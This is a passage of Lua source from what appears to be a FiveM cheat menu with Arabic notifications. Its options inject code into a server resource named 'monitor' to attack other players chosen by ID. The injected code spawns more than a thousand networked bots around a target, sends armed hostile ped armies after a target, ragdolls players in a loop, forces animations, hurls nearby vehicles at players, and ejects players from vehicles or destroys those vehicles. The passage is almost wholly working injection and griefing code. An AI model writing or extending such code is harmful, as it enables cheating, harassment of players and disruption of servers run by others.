                                        "s_m_y_chef_01", "s_m_y_clown_01", "s_m_y_construct_01",
                                        "s_m_y_cop_01", "s_m_y_dealer_01", "s_m_y_fireman_01",
                                        "s_m_y_garbage", "s_m_y_marine_01", "s_m_y_mime", "s_m_y_pestcont_01",
                                        "s_m_y_pilot_01", "s_m_y_prisoner_01", "s_m_y_ranger_01",
                                        "s_m_y_sheriff_01", "s_m_y_swat_01", "s_m_y_valet_01",
                                        "s_m_y_waiter_01", "s_m_y_xmech_01", "s_f_m_fembarber",
                                        "s_f_m_maid_01", "s_f_m_shop_high", "s_f_y_airhostess_01",
                                        "s_f_y_bartender_01", "s_f_y_cop_01", "s_f_y_factory_01",
                                        "s_f_y_hooker_01", "s_f_y_hooker_02", "s_f_y_hooker_03"
                                    }
                                    local selectedModel = models[math.random(#models)]
                                    local hash = GetHashKey(selectedModel)
                                    RequestModel(hash)
                                    local timeout = 0
                                    while not HasModelLoaded(hash) and timeout < 100 do
                                        Wait(10)
                                        timeout = timeout + 1
                                    end
                                    if HasModelLoaded(hash) then
                                        local bot = CreatePed(4, hash, coords.x, coords.y, coords.z, math.random(0, 360), true, false)
                                        if DoesEntityExist(bot) then
                                            SetEntityVisible(bot, true, false)
                                            SetEntityAlpha(bot, 255, false)
                                            SetEntityCollision(bot, true, true)
                                            SetEntityVisibleToPlayer(bot, myPlayerId, false)
                                            FreezeEntityPosition(bot, true)
                                            SetBlockingOfNonTemporaryEvents(bot, true)
                                            SetPedAsNoLongerNeeded(bot)
                                            NetworkRegisterEntityAsNetworked(bot)
                                            SetNetworkIdExistsOnAllMachines(NetworkGetNetworkIdFromEntity(bot), true)
                                            SetNetworkIdCanMigrate(NetworkGetNetworkIdFromEntity(bot), false)
                                            CreateThread(function()
                                                local timer = 0
                                                while timer < 60000 and DoesEntityExist(bot) do
                                                    Wait(500)
                                                    timer = timer + 500
                                                    SetEntityVisibleToPlayer(bot, myPlayerId, false)
                                                    SetEntityNoCollisionEntity(bot, myPed, true)
                                                end
                                            end)
                                        end
                                        SetModelAsNoLongerNeeded(hash)
                                    end
                                    return bot
                                end
                                local function executeSelectiveBotSpawn()
                                    local targetPlayer = GetPlayerFromServerId(targetId)
                                    if targetPlayer ~= -1 then
                                        local targetPed = GetPlayerPed(targetPlayer)
                                        if DoesEntityExist(targetPed) then
                                            local targetCoords = GetEntityCoords(targetPed)
                                            for i = 1, 1110 do
                                                local angle = (i * 137.5) % 360
                                                local radius = 3 + (i % 20)
                                                local height = -1 + (i % 10) * 0.5
                                                local offsetX = radius * math.cos(math.rad(angle))
                                                local offsetY = radius * math.sin(math.rad(angle))
                                                local spawnCoords = vector3(
                                                    targetCoords.x + offsetX,
                                                    targetCoords.y + offsetY,
                                                    targetCoords.z + height
                                                )
                                                CreateThread(function()
                                                    Wait(i * 50)
                                                    spawnSelectiveBot(spawnCoords)
                                                end)
                                            end
                                        end
                                    end
                                end
                                executeSelectiveBotSpawn()
                            ]])
                            SendNotification("نجاح", "جارٍ سبون 1110 بوت على اللاعب " .. targetId .. " (غير مرئيين لك)! 👻")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 3 then -- Spawn Angry Ped Army (Very Risky)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local spawnCount = 0
                                local active = true
                                local spawnedPeds = {}
                                local pedModels = {
                                    "g_m_y_mexgang_01", "g_m_y_lost_01", "g_m_m_chicold_01",
                                    "s_m_y_dealer_01", "g_m_y_ballaorig_01", "g_m_y_korean_01",
                                    "g_m_y_salvagoon_01", "g_m_y_strpunk_01", "g_m_m_armboss_01",
                                    "g_m_m_armgoon_01", "g_m_y_famca_01", "g_m_y_mexgoon_01",
                                    "g_m_y_pologoon_01", "g_m_y_prisoner_01", "s_m_y_prismuscl_01"
                                }
                                local weapons = {
                                    "WEAPON_PISTOL", "WEAPON_COMBATPISTOL", "WEAPON_MICROSMG",
                                    "WEAPON_SMG", "WEAPON_ASSAULTRIFLE", "WEAPON_CARBINERIFLE",
                                    "WEAPON_PUMPSHOTGUN", "WEAPON_SAWNOFFSHOTGUN"
                                }
                                local function spawnAngryPed(targetPed, index)
                                    local coords = GetEntityCoords(targetPed)
                                    local spawnDistance = math.random(8, 25)
                                    local angle = math.random(0, 360)
                                    local heightOffset = math.random(-2, 2)
                                    local x = coords.x + spawnDistance * math.cos(math.rad(angle))
                                    local y = coords.y + spawnDistance * math.sin(math.rad(angle))
                                    local z = coords.z + heightOffset
                                    local retval, groundZ = GetGroundZFor_3dCoord(x, y, z + 10.0, false)
                                    if retval then
                                        z = groundZ + 1.0
                                    end
                                    local pedModel = GetHashKey(pedModels[math.random(#pedModels)])
                                    RequestModel(pedModel)
                                    local timeout = 0
                                    while not HasModelLoaded(pedModel) and timeout < 100 do
                                        Citizen.Wait(10)
                                        timeout = timeout + 1
                                    end
                                    if not HasModelLoaded(pedModel) then
                                        return nil
                                    end
                                    local ped = CreatePed(4, pedModel, x, y, z, angle, false, false)
                                    if DoesEntityExist(ped) then
                                        NetworkRegisterEntityAsNetworked(ped)
                                        local netId = NetworkGetNetworkIdFromEntity(ped)
                                        SetNetworkIdExistsOnAllMachines(netId, true)
                                        SetNetworkIdCanMigrate(netId, true)
                                        SetEntityAsMissionEntity(ped, true, true)
                                        local randomWeapon = weapons[math.random(#weapons)]
                                        GiveWeaponToPed(ped, GetHashKey(randomWeapon), 250, false, true)
                                        SetPedArmour(ped, math.random(50, 100))
                                        SetPedMaxHealth(ped, math.random(200, 300))
                                        SetEntityHealth(ped, GetPedMaxHealth(ped))
                                        SetPedAccuracy(ped, math.random(60, 85))
                                        SetPedShootRate(ped, math.random(50, 100))
                                        SetPedCombatAbility(ped, 2)
                                        SetPedCombatMovement(ped, math.random(1, 3))
                                        SetPedCombatRange(ped, math.random(0, 2))
                                        SetPedCombatAttributes(ped, 5, true)
                                        SetPedCombatAttributes(ped, 46, true)
                                        SetPedCombatAttributes(ped, 0, true)
                                        SetPedCombatAttributes(ped, 1, true)
                                        SetPedCombatAttributes(ped, 2, true)
                                        SetPedFleeAttributes(ped, 0, false)
                                        SetPedAsEnemy(ped, true)
                                        local relationshipHashes = {
                                            GetHashKey("HATES_PLAYER"),
                                            GetHashKey("WILD_ANIMAL"),
                                            GetHashKey("GUARD_DOG")
                                        }
                                        SetPedRelationshipGroupHash(ped, relationshipHashes[math.random(#relationshipHashes)])
                                        local combatType = math.random(1, 3)
                                        if combatType == 1 then
                                            TaskCombatPed(ped, targetPed, 0, 16)
                                        elseif combatType == 2 then
                                            TaskShootAtEntity(ped, targetPed, -1, GetHashKey("FIRING_PATTERN_FULL_AUTO"))
                                        else
                                            TaskCombatHatedTargetsAroundPed(ped, 50.0, 0)
                                        end
                                        if math.random(1, 5) == 1 then
                                            SetPedComponentVariation(ped, 0, math.random(0, 10), 0, 0)
                                        end
                                        table.insert(spawnedPeds, ped)
                                        local deleteTime = math.random(180000, 300000)
                                        Citizen.SetTimeout(deleteTime, function()
                                            if DoesEntityExist(ped) then
                                                SetEntityAlpha(ped, 200, false)
                                                Citizen.Wait(1000)
                                                SetEntityAlpha(ped, 100, false)
                                                Citizen.Wait(1000)
                                                SetEntityAlpha(ped, 0, false)
                                                Citizen.Wait(500)
                                                DeleteEntity(ped)
                                            end
                                        end)
                                        Citizen.CreateThread(function()
                                            while DoesEntityExist(ped) and active do
                                                Citizen.Wait(5000)
                                                if GetEntityHealth(ped) > 0 then
                                                    local currentTarget = GetPedTasksIdentifier(ped)
                                                    if not currentTarget then
                                                        TaskCombatPed(ped, targetPed, 0, 16)
                                                    end
                                                end
                                            end
                                        end)
                                    end
                                    SetModelAsNoLongerNeeded(pedModel)
                                    return ped
                                end
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    if DoesEntityExist(targetPed) then
                                        print("Spawning army gradually...")
                                        for i = 1, 10 do
                                            Citizen.CreateThread(function()
                                                Citizen.Wait(i * math.random(200, 500))
                                                local ped = spawnAngryPed(targetPed, i)
                                                if ped then
                                                    spawnCount = spawnCount + 1
                                                end
                                            end)
                                        end
                                        Citizen.CreateThread(function()
                                            while active and spawnCount < 30 do
                                                Citizen.Wait(math.random(3000, 6000))
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer ~= -1 then
                                                    local targetPed = GetPlayerPed(targetPlayer)
                                                    if DoesEntityExist(targetPed) then
                                                        spawnCount = spawnCount + 1
                                                        spawnAngryPed(targetPed, spawnCount)
                                                    end
                                                end
                                            end
                                        end)
                                        print("Initial squad spawned! Press U for more (max 30), Backspace to stop")
                                    end
                                end
                                Citizen.CreateThread(function()
                                    while active do
                                        Citizen.Wait(0)
                                        if IsControlJustPressed(0, 303) and spawnCount < 30 then
                                            local targetPlayer = GetPlayerFromServerId(targetId)
                                            if targetPlayer ~= -1 then
                                                local targetPed = GetPlayerPed(targetPlayer)
                                                if DoesEntityExist(targetPed) then
                                                    spawnCount = spawnCount + 1
                                                    spawnAngryPed(targetPed, spawnCount)
                                                    if spawnCount % 5 == 0 then
                                                        print("Army size: " .. spawnCount .. "/30")
                                                    end
                                                end
                                            end
                                        end
                                        if IsControlJustPressed(0, 194) then
                                            active = false
                                            print("Cleaning up army...")
                                            for i, ped in ipairs(spawnedPeds) do
                                                if DoesEntityExist(ped) then
                                                    Citizen.CreateThread(function()
                                                        Citizen.Wait(i * 50)
                                                        if DoesEntityExist(ped) then
                                                            SetEntityAlpha(ped, 0, false)
                                                            DeleteEntity(ped)
                                                        end
                                                    end)
                                                end
                                            end
                                            print("Army mode stopped! Total spawned: " .. spawnCount)
                                        end
                                    end
                                end)
                            ]])
                            SendNotification("نجاح", "تم سبون فرقة تكتيكية على اللاعب " .. targetId .. "! اضغط U للمزيد (الحد الأقصى 30)، وBackspace للإيقاف")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 4 then -- Spawn Angry Ped Army
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local spawnCount = 0
                                local active = true
                                local pedModels = {
                                    "g_m_y_mexgang_01", "g_m_y_lost_01", "g_m_m_chicold_01",
                                    "s_m_y_dealer_01", "g_m_y_ballaorig_01", "g_m_y_korean_01",
                                    "g_m_y_salvagoon_01", "g_m_y_strpunk_01", "g_m_m_armboss_01",
                                    "g_m_m_armgoon_01"
                                }
                                local function spawnAngryPed(targetPed, index)
                                    local coords = GetEntityCoords(targetPed)
                                    local angle = (index * 18) % 360
                                    local radius = 5.0 + (index % 3) * 2
                                    local x = coords.x + radius * math.cos(math.rad(angle))
                                    local y = coords.y + radius * math.sin(math.rad(angle))
                                    local z = coords.z
                                    local pedModel = GetHashKey(pedModels[math.random(#pedModels)])
                                    RequestModel(pedModel)
                                    while not HasModelLoaded(pedModel) do
                                        Citizen.Wait(10)
                                    end
                                    local ped = CreatePed(26, pedModel, x, y, z, angle + 180, true, false)
                                    if DoesEntityExist(ped) then
                                        local netId = NetworkGetNetworkIdFromEntity(ped)
                                        SetNetworkIdExistsOnAllMachines(netId, true)
                                        SetNetworkIdCanMigrate(netId, true)
                                        GiveWeaponToPed(ped, GetHashKey("WEAPON_MICROSMG"), 9999, false, true)
                                        GiveWeaponToPed(ped, GetHashKey("WEAPON_COMBATPISTOL"), 9999, false, true)
                                        SetPedArmour(ped, 100)
                                        SetPedMaxHealth(ped, 500)
                                        SetEntityHealth(ped, 500)
                                        SetPedAccuracy(ped, 100)
                                        SetPedCombatAbility(ped, 100)
                                        SetPedCombatAttributes(ped, 5, true)
                                        SetPedCombatAttributes(ped, 46, true)
                                        SetPedFleeAttributes(ped, 0, false)
                                        SetPedAsEnemy(ped, true)
                                        TaskCombatPed(ped, targetPed, 0, 16)
                                        Citizen.SetTimeout(300000, function()
                                            if DoesEntityExist(ped) then
                                                DeleteEntity(ped)
                                            end
                                        end)
                                    end
                                    SetModelAsNoLongerNeeded(pedModel)
                                    return ped
                                end
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    if DoesEntityExist(targetPed) then
                                        print("Spawning initial 20 peds...")
                                        for i = 1, 20 do
                                            Citizen.CreateThread(function()
                                                Citizen.Wait(i * 100)
                                                spawnAngryPed(targetPed, i)
                                                spawnCount = spawnCount + 1
                                            end)
                                        end
                                        print("Initial army spawned! Press U for more, Backspace to stop")
                                    end
                                end
                                Citizen.CreateThread(function()
                                    while active do
                                        Citizen.Wait(0)
                                        if IsControlJustPressed(0, 303) then
                                            local targetPlayer = GetPlayerFromServerId(targetId)
                                            if targetPlayer ~= -1 then
                                                local targetPed = GetPlayerPed(targetPlayer)
                                                if DoesEntityExist(targetPed) then
                                                    spawnCount = spawnCount + 1
                                                    spawnAngryPed(targetPed, spawnCount)
                                                    if spawnCount % 10 == 0 then
                                                        print("Army size: " .. spawnCount .. " peds!")
                                                    end
                                                end
                                            end
                                        end
                                        if IsControlJustPressed(0, 194) then
                                            active = false
                                            print("Army mode stopped! Total spawned: " .. spawnCount)
                                        end
                                    end
                                end)
                            ]])
                            SendNotification("نجاح", "تم سبون 20 شخصية على اللاعب " .. targetId .. "! اضغط U للمزيد، وBackspace للإيقاف")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 5 then -- Invisible Punch Loop
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                Citizen.CreateThread(function()
                                    local timer = 0
                                    while timer < 60000 do
                                        Citizen.Wait(2000)
                                        timer = timer + 2000
                                        local targetPlayer = GetPlayerFromServerId(targetId)
                                        if targetPlayer ~= -1 then
                                            local targetPed = GetPlayerPed(targetPlayer)
                                            if DoesEntityExist(targetPed) then
                                                local angle = math.random(0, 360)
                                                local force = vector3(
                                                    math.cos(math.rad(angle)) * 50,
                                                    math.sin(math.rad(angle)) * 50,
                                                    5.0
                                                )
                                                SetPedToRagdoll(targetPed, 1000, 1000, 0, true, true, false)
                                                ApplyForceToEntity(targetPed, 1, force.x, force.y, force.z, 0, 0, 0, 0, false, true, true, false, true)
                                                local coords = GetEntityCoords(targetPed)
                                                PlaySoundFromCoord(-1, "Punch_Hit_Reaction", coords.x, coords.y, coords.z, "MELEE_SOUNDS", true, 50, false)
                                                if timer % 6000 == 0 then
                                                    UseParticleFxAssetNextCall("core")
                                                    StartParticleFxNonLoopedAtCoord("blood_entry_head", coords.x, coords.y, coords.z + 1.0, 0.0, 0.0, 0.0, 1.0, false, false, false)
                                                end
                                            end
                                        end
                                    end
                                end)
                            ]])
                            SendNotification("نجاح", "تم تفعيل حلقة اللكم غير المرئي على اللاعب " .. targetId .. "! 👊")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 6 then -- Make Player Drunk
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                RequestAnimSet("move_m@drunk@verydrunk")
                                while not HasAnimSetLoaded("move_m@drunk@verydrunk") do
                                    Citizen.Wait(10)
                                end
                                SetPedMovementClipset(targetPed, "move_m@drunk@verydrunk", 1.0)
                                SetPedIsDrunk(targetPed, true)
                                SetPedConfigFlag(targetPed, 100, true)
                                Citizen.CreateThread(function()
                                    local timer = 0
                                    while timer < 180000 do
                                        Citizen.Wait(1000)
                                        timer = timer + 1000
                                        if DoesEntityExist(targetPed) then
                                            SetPedMovementClipset(targetPed, "move_m@drunk@verydrunk", 1.0)
                                            SetPedCanRagdoll(targetPed, false)
                                            if timer % 5000 == 0 then
                                                local heading = GetEntityHeading(targetPed)
                                                SetEntityHeading(targetPed, heading + math.random(-20, 20))
                                                TaskWanderStandard(targetPed, 10.0, 10)
                                            end
                                            if timer % 30000 == 0 then
                                                local drunkMessages = {
                                                    "🍺 Still drunk! 🍺",
                                                    "🥴 Wasted! 🥴",
                                                    "🍻 Cheers! 🍻",
                                                    "😵‍💫 Dizzy! 😵‍💫"
                                                }
                                                SendNotification("في حالة سُكر", drunkMessages[math.random(#drunkMessages)])
                                            end
                                        else
                                            break
                                        end
                                    end
                                    if DoesEntityExist(targetPed) then
                                        ResetPedMovementClipset(targetPed, 0.0)
                                        SetPedIsDrunk(targetPed, false)
                                        SetPedCanRagdoll(targetPed, true)
                                        ClearPedTasks(targetPed)
                                    end
                                    SendNotification("واعٍ", "انتهى تأثير السُكر للمعرّف " .. targetId)
                                end)
                                SendNotification("نجاح", "اللاعب " .. targetId .. " أصبح في حالة سُكر لمدة 3 دقائق!")
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 7 then -- Make Player Dance
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local dances = {
                                    {"anim@amb@nightclub@dancers@crowddance_facedj@hi_intensity", "hi_dance_facedj_09_v1_male^1"},
                                    {"anim@amb@nightclub@dancers@crowddance_facedj@hi_intensity", "hi_dance_facedj_09_v2_male^1"},
                                    {"anim@amb@nightclub@mini@dance@dance_solo@male@var_b@", "high_center"},
                                    {"anim@amb@nightclub@mini@dance@dance_solo@female@var_a@", "high_center"},
                                    {"anim@amb@nightclub@dancers@podium_dancers@", "hi_dance_facedj_17_v2_male^5"},
                                    {"anim@amb@nightclub@dancers@crowddance_groups@hi_intensity", "hi_dance_crowd_13_v2_male^1"},
                                    {"anim@amb@nightclub@dancers@crowddance_groups@hi_intensity", "hi_dance_crowd_17_v1_male^1"},
                                    {"anim@amb@casino@mini@dance@dance_solo@female@var_b@", "high_center"},
                                    {"anim@amb@nightclub@lazlow@hi_podium@", "danceidle_hi_11_buttwiggle_b_laz"},
                                    {"timetable@tracy@ig_5@idle_b", "idle_e"},
                                    {"mini@strip_club@idles@stripper", "stripper_idle_02"},
                                    {"anim@amb@nightclub@peds@", "rcmme_amanda1_stand_loop_cop"},
                                    {"anim@amb@nightclub@dancers@solomun_entourage@", "mi_dance_facedj_17_v1_female^1"},
                                    {"anim@mp_player_intcelebrationfemale@karate_chops", "karate_chops"},
                                    {"anim@mp_player_intcelebrationmale@karate_chops", "karate_chops"},
                                    {"mp_safehouse", "lap_dance_girl"},
                                    {"misschinese2_crystalmazemcs1_cs", "dance_loop_tao"},
                                    {"missfbi3_sniping", "dance_m_default"}
                                }
                                for _, dance in ipairs(dances) do
                                    RequestAnimDict(dance[1])
                                    while not HasAnimDictLoaded(dance[1]) do
                                        Citizen.Wait(10)
                                    end
                                end
                                Citizen.CreateThread(function()
                                    local timer = 0
                                    local targetPlayer = GetPlayerFromServerId(targetId)
                                    if targetPlayer ~= -1 then
                                        local targetPed = GetPlayerPed(targetPlayer)
                                        PlaySoundFromEntity(-1, "DANCE_LOOP", targetPed, "Lowrider_DLC_Garage_Generic_Sounds", true, 0)
                                        while timer < 120000 do
                                            Citizen.Wait(3000)
                                            timer = timer + 3000
                                            if DoesEntityExist(targetPed) then
                                                local dance = dances[math.random(#dances)]
                                                NetworkRequestControlOfEntity(targetPed)
                                                ClearPedTasks(targetPed)
                                                TaskPlayAnim(targetPed, dance[1], dance[2], 8.0, -8.0, -1, 1, 0, false, false, false)
                                                if timer % 6000 == 0 then
                                                    local coords = GetEntityCoords(targetPed)
                                                    UseParticleFxAssetNextCall("scr_ba_club")
                                                    StartParticleFxNonLoopedAtCoord("scr_ba_club_confetti", coords.x, coords.y, coords.z + 2, 0.0, 0.0, 0.0, 2.0, false, false, false)
                                                    UseParticleFxAssetNextCall("scr_trevor1")
                                                    StartParticleFxNonLoopedOnEntity("scr_trev1_trailer_boosh", targetPed, 0.0, 0.0, 1.0, 0.0, 0.0, 0.0, 1.5, false, false, false)
                                                end
                                                if timer % 10000 == 0 then
                                                    PlaySoundFromEntity(-1, "DANCE_HEARTBEAT", targetPed, "Lowrider_DLC_Garage_Generic_Sounds", true, 0)
                                                end
                                            else
                                                break
                                            end
                                        end
                                        if DoesEntityExist(targetPed) then
                                            ClearPedTasks(targetPed)
                                            StopSound(-1)
                                        end
                                    end
                                end)
                            ]])
                            SendNotification("نجاح", "تم إجبار اللاعب " .. targetId .. " على الرقص! 🕺💃")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                end
            elseif currentSection == 103 then
                if id == 1 then -- Attack With ALL Vehicles
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    if vehicleChaosActive then
                                        SendNotification("تحذير", "فوضى المركبات مفعلة بالفعل! استخدم زر الإيقاف.")
                                    else
                                        vehicleChaosActive = true
                                        attachedVehicles = {}
                                        local targetCoords = GetEntityCoords(targetPed)
                                        local vehicles = {}
                                        local maxVehicles = 15
                                        local handle, vehicle = FindFirstVehicle()
                                        if handle ~= -1 then
                                            repeat
                                                if DoesEntityExist(vehicle) then
                                                    local vehCoords = GetEntityCoords(vehicle)
                                                    local distance = #(targetCoords - vehCoords)
                                                    if distance <= 100.0 and #vehicles < maxVehicles then
                                                        table.insert(vehicles, vehicle)
                                                    end
                                                end
                                                success, vehicle = FindNextVehicle(handle)
                                            until not success or #vehicles >= maxVehicles
                                            EndFindVehicle(handle)
                                        end
                                        if #vehicles == 0 then
                                            SendNotification("خطأ", "لم يتم العثور على مركبات قريبة للمعرّف " .. targetId)
                                            vehicleChaosActive = false
                                        else
                                            SendNotification("وضع الفوضى", "يتم إطلاق " .. #vehicles .. " مركبة نحو المعرّف " .. targetId)
                                            for i, vehicle in ipairs(vehicles) do
                                                if DoesEntityExist(vehicle) then
                                                    SetEntityAsMissionEntity(vehicle, true, true)
                                                    SetEntityInvincible(vehicle, true)
                                                    SetVehicleBodyHealth(vehicle, 50000.0)
                                                    SetVehicleEngineHealth(vehicle, 50000.0)
                                                    SetEntityCanBeDamaged(vehicle, false)
                                                    SetVehicleCanBreak(vehicle, false)
                                                    NetworkRequestControlOfEntity(vehicle)
                                                    local timeout = 0
                                                    while not NetworkHasControlOfEntity(vehicle) and timeout < 50 do
                                                        Citizen.Wait(10)
                                                        NetworkRequestControlOfEntity(vehicle)
                                                        timeout = timeout + 1
                                                    end
                                                    local netId = NetworkGetNetworkIdFromEntity(vehicle)
                                                    SetNetworkIdCanMigrate(netId, false)
                                                    NetworkSetNetworkIdDynamic(netId, true)
                                                    table.insert(attachedVehicles, vehicle)
                                                end
                                            end
                                            Citizen.CreateThread(function()
                                                local chaosTime = 0
                                                local maxChaosTime = 30
                                                while vehicleChaosActive and chaosTime < maxChaosTime do
                                                    Citizen.Wait(1000)
                                                    chaosTime = chaosTime + 1
                                                    if not DoesEntityExist(targetPed) then
                                                        vehicleChaosActive = false
                                                        break
                                                    end
                                                    local targetCoords = GetEntityCoords(targetPed)
                                                    for i, vehicle in ipairs(attachedVehicles) do
                                                        if DoesEntityExist(vehicle) then
                                                            if not NetworkHasControlOfEntity(vehicle) then
                                                                NetworkRequestControlOfEntity(vehicle)
                                                                SetEntityAsMissionEntity(vehicle, true, true)
                                                            end
                                                            local vehCoords = GetEntityCoords(vehicle)
                                                            local direction = targetCoords - vehCoords
                                                            local dist = #direction
                                                            if dist > 5.0 then
                                                                local norm = direction / dist
                                                                ApplyForceToEntity(vehicle, 1,
                                                                    norm.x * math.random(900, 1400),
                                                                    norm.y * math.random(900, 1400),
                                                                    norm.z * math.random(20, 50),
                                                                    0.0, 0.0, 0.0,
                                                                    0, false, true, true, false, true)
                                                            end
                                                            StartVehicleHorn(vehicle, math.random(500, 1500), GetHashKey("HELDDOWN"), false)
                                                        end
                                                    end
                                                    if chaosTime % 10 == 0 then
                                                       SendNotification("فوضى مفعلة", "الوقت المتبقي: " .. (maxChaosTime - chaosTime) .. " ثانية للمعرّف " .. targetId)
                                                    end
                                                end
                                                if vehicleChaosActive then
                                                    vehicleChaosActive = false
                                                    for _, vehicle in ipairs(attachedVehicles) do
                                                        if DoesEntityExist(vehicle) then
                                                            SetEntityInvincible(vehicle, false)
                                                            SetVehicleAlarm(vehicle, false)
                                                            SetVehicleLights(vehicle, 0)
                                                        end
                                                    end
                                                    attachedVehicles = {}
                                                    SendNotification("وضع الفوضى", "انتهت فوضى المركبات تلقائيًا للمعرّف " .. targetId)
                                                end
                                            end)
                                        end
                                    end
                                end
                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 2 then -- Enter Player Vehicle
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    local vehicle = GetVehiclePedIsIn(targetPed, false)
                                    if vehicle and vehicle ~= 0 then
                                        local playerPed = PlayerPedId()
                                        local freeSeat = -1
                                        for seat = 0, GetVehicleMaxNumberOfPassengers(vehicle) do
                                            if IsVehicleSeatFree(vehicle, seat) then
                                                freeSeat = seat
                                                break
                                            end
                                        end
                                        if freeSeat ~= -1 then
                                            TaskWarpPedIntoVehicle(playerPed, vehicle, freeSeat)
                                            SendNotification("اللاعبين", "دخلت مركبة اللاعب " .. targetId)
                                        else
                                            SendNotification("خطأ", "لا توجد مقاعد فارغة في مركبة المعرّف " .. targetId)
                                        end
                                    else
                                        SendNotification("خطأ", "اللاعب " .. targetId .. " ليس داخل مركبة")
                                    end
                                else
                                    SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                                end
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 5 then -- Vehicle Ejector Seat
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    if IsPedInAnyVehicle(targetPed, false) then
                                        local vehicle = GetVehiclePedIsIn(targetPed, false)
                                        local vehCoords = GetEntityCoords(vehicle)
                                        PlaySoundFromCoord(-1, "PIN_BUTTON", vehCoords.x, vehCoords.y, vehCoords.z, "ATM_SOUNDS", true, 50, false)
                                        Citizen.Wait(1000)
                                        ClearPedTasksImmediately(targetPed)
                                        TaskLeaveVehicle(targetPed, vehicle, 4160)
                                        Citizen.Wait(100)
                                        SetEntityVelocity(targetPed, 0.0, 0.0, 100.0)
                                        SetPedToRagdoll(targetPed, 5000, 5000, 0, true, true, false)
                                        AddExplosion(vehCoords.x, vehCoords.y, vehCoords.z - 1, 7, 1.0, true, false, 1.0)
                                        Citizen.CreateThread(function()
                                            Citizen.Wait(3000)
                                            if DoesEntityExist(targetPed) then
                                                GiveWeaponToPed(targetPed, GetHashKey("GADGET_PARACHUTE"), 1, false, true)
                                                TaskParachute(targetPed, true)
                                            end
                                        end)
                                        print("EJECTOR SEAT ACTIVATED!")
                                    else
                                        print("Player not in vehicle")
                                    end
                                else
                                    print("Player not found")
                                end
                            ]])
                            SendNotification("Success", "Ejector seat activated on player " .. targetId .. "! 🚀")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 6 then -- Bug Vehicle EXTREME
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                Citizen.CreateThread(function()
                                    local targetPlayer = GetPlayerFromServerId(targetId)
                                    if targetPlayer ~= -1 then
                                        local targetPed = GetPlayerPed(targetPlayer)
                                        if IsPedInAnyVehicle(targetPed, false) then
                                            local vehicle = GetVehiclePedIsIn(targetPed, false)
                                            ClearPedTasksImmediately(targetPed)
                                            TaskLeaveVehicle(targetPed, vehicle, 4160)
                                            Citizen.Wait(500)
                                            SetPedToRagdoll(targetPed, 3000, 3000, 0, true, true, false)
                                            SetVehicleDoorsLocked(vehicle, 10)
                                            SetVehicleBodyHealth(vehicle, 0)
                                            SetVehicleEngineHealth(vehicle, -4000)
                                            SetVehiclePetrolTankHealth(vehicle, -4000)
                                            for i = 0, 7 do
                                                SetVehicleTyreBurst(vehicle, i, true, 1000)
                                            end
                                            StartVehicleFire(vehicle)
                                            SetVehicleEngineOn(vehicle, false, true, true)
                                            SetVehicleUndriveable(vehicle, true)
                                            print("Vehicle bugged!")
                                            local timer = 0
